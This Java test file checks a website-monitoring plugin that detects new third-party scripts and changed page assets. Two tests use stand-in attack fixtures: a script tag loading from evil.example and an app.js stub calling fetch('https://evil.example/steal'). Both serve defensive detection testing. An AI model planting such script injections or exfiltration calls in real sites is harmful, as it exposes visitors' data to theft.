package com.markushennig.homeguard.plugins.website;

import static com.github.tomakehurst.wiremock.client.WireMock.aResponse;
import static com.github.tomakehurst.wiremock.client.WireMock.get;
import static com.github.tomakehurst.wiremock.core.WireMockConfiguration.wireMockConfig;
import static org.assertj.core.api.Assertions.assertThat;
import static org.assertj.core.api.Assertions.assertThatThrownBy;

import com.github.tomakehurst.wiremock.junit5.WireMockExtension;
import com.markushennig.homeguard.core.check.CheckOutcome;
import com.markushennig.homeguard.core.check.Severity;
import com.markushennig.homeguard.core.finding.FindingLifecycle;
import com.markushennig.homeguard.core.finding.LifecycleEvent;
import com.markushennig.homeguard.core.testing.InMemoryLifecycleStore;
import com.markushennig.homeguard.core.testing.TestContext;
import java.io.IOException;
import java.time.Clock;
import java.time.Instant;
import java.util.List;
import org.junit.jupiter.api.BeforeEach;
import org.junit.jupiter.api.Test;
import org.junit.jupiter.api.extension.RegisterExtension;
import tools.jackson.databind.JsonNode;

class ContentAndScriptSourcesTest {

    @RegisterExtension
    static WireMockExtension wm = WireMockExtension.newInstance()
            .options(wireMockConfig().dynamicPort().dynamicHttpsPort()).build();

    private static final String PAGE = """
            <!DOCTYPE html><html><head>
            <meta name="csrf-token" content="%s">
            <link rel="stylesheet" href="/style.css">
            <script src="/app.js" nonce="%s"></script>
            <script src="https://cdn.example.net/lib.js"></script>
            %s
            </head><body><h1>Hello</h1>
            <iframe src="https://www.youtube-nocookie.com/embed/x"></iframe>
            </body></html>
            """;

    private Endpoints endpoints;
    private final TestContext ctx = TestContext.of(Clock.systemUTC()).withHttp(WebsiteTestSupport.http());

    @BeforeEach
    void setUp() {
        endpoints = Endpoints.local("localhost", wm.getPort(), wm.getHttpsPort());
        wm.stubFor(get("/app.js").willReturn(aResponse().withBody("console.log('v1')")));
        wm.stubFor(get("/style.css").willReturn(aResponse().withBody("h1{color:red}")));
    }

    private static void page(String token, String nonce, String extraHead) {
        wm.stubFor(get("/").willReturn(aResponse().withStatus(200).withHeader("Content-Type", "text/html")
                .withBody(PAGE.formatted(token, nonce, extraHead))));
    }

    private JsonNode scripts() throws Exception {
        return ((CheckOutcome.Snapshot) new ScriptSourcesCheck(endpoints).run(WebsiteTestSupport.asset("example.test"), ctx))
                .content();
    }

    private JsonNode content() throws Exception {
        return ((CheckOutcome.Snapshot) new ContentCheck(endpoints).run(WebsiteTestSupport.asset("example.test"), ctx))
                .content();
    }

    @Test
    void scriptSourcesListOnlyThirdPartyHosts() throws Exception {
        page("t1", "n1", "");

        JsonNode snapshot = scripts();

        assertThat(snapshot.get("scripts").toString()).isEqualTo("[\"cdn.example.net\"]");
        assertThat(snapshot.get("iframes").toString()).isEqualTo("[\"www.youtube-nocookie.com\"]");
    }

    @Test
    void injectedEvilScriptRaisesCriticalFinding() throws Exception {
        var check = new ScriptSourcesCheck(endpoints);
        var asset = WebsiteTestSupport.asset("example.test");
        var store = new InMemoryLifecycleStore();
        var lifecycle = new FindingLifecycle(List.of());

        page("t1", "n1", "");
        lifecycle.onSnapshot(store, check, asset, check.defaultSeverity(),
                (CheckOutcome.Snapshot) check.run(asset, ctx), ctx, Instant.now());

        page("t2", "n2", "<script src=\"https://evil.example/x.js\"></script>");
        LifecycleEvent event = lifecycle.onSnapshot(store, check, asset, check.defaultSeverity(),
                (CheckOutcome.Snapshot) check.run(asset, ctx), ctx, Instant.now());

        assertThat(event.type()).isEqualTo(LifecycleEvent.Type.FINDING_OPENED);
        assertThat(event.finding().severity).isEqualTo(Severity.CRITICAL);
        assertThat(event.finding().details.get("diff").toString()).contains("evil.example");
    }

    @Test
    void contentHashIgnoresNoncesAndCsrfTokens() throws Exception {
        page("token-a", "nonce-a", "");
        JsonNode first = content();
        page("token-b", "nonce-b", "");
        JsonNode second = content();

        assertThat(second).isEqualTo(first);
        assertThat(first.at("/pages/~1/assets").has("/app.js")).isTrue();
        assertThat(first.at("/pages/~1/assets").has("/style.css")).isTrue();
        assertThat(first.at("/pages/~1/assets").size()).as("third-party scripts are not hashed").isEqualTo(2);
    }

    @Test
    void changedJavascriptChangesTheSnapshot() throws Exception {
        page("t", "n", "");
        JsonNode before = content();
        wm.stubFor(get("/app.js").willReturn(aResponse().withBody("fetch('https://evil.example/steal')")));

        JsonNode after = content();

        assertThat(after.at("/pages/~1/html")).isEqualTo(before.at("/pages/~1/html"));
        assertThat(after.at("/pages/~1/assets/~1app.js")).isNotEqualTo(before.at("/pages/~1/assets/~1app.js"));
    }

    @Test
    void outageTakesNoSnapshot() throws Exception {
        page("t", "n", "");
        wm.stubFor(get("/app.js").willReturn(aResponse().withStatus(503)));
        assertThatThrownBy(this::content).as("asset").isInstanceOf(IOException.class).hasMessageContaining("503");

        for (int status : new int[] {429, 500, 502, 503}) {
            wm.stubFor(get("/").willReturn(aResponse().withStatus(status).withBody("<h1>Down</h1>")));
            assertThatThrownBy(this::content).as("content " + status).isInstanceOf(IOException.class);
            assertThatThrownBy(this::scripts).as("scripts " + status).isInstanceOf(IOException.class);
        }
        wm.stubFor(get("/").willReturn(aResponse().withStatus(403).withHeader("cf-mitigated", "challenge")));
        assertThatThrownBy(this::content).as("bot challenge").isInstanceOf(IOException.class);
    }

    @Test
    void removedPageAndRemovedAssetAreRealChanges() throws Exception {
        page("t", "n", "");
        wm.stubFor(get("/app.js").willReturn(aResponse().withStatus(404)));
        assertThat(content().at("/pages/~1/assets/~1app.js").asString()).isEqualTo("http-404");

        wm.stubFor(get("/").willReturn(aResponse().withStatus(404).withBody("gone")));
        assertThat(content().at("/pages/~1/status").asInt()).isEqualTo(404);
        assertThatThrownBy(this::scripts).as("an error page must not become the script baseline")
                .isInstanceOf(IOException.class);
    }
}
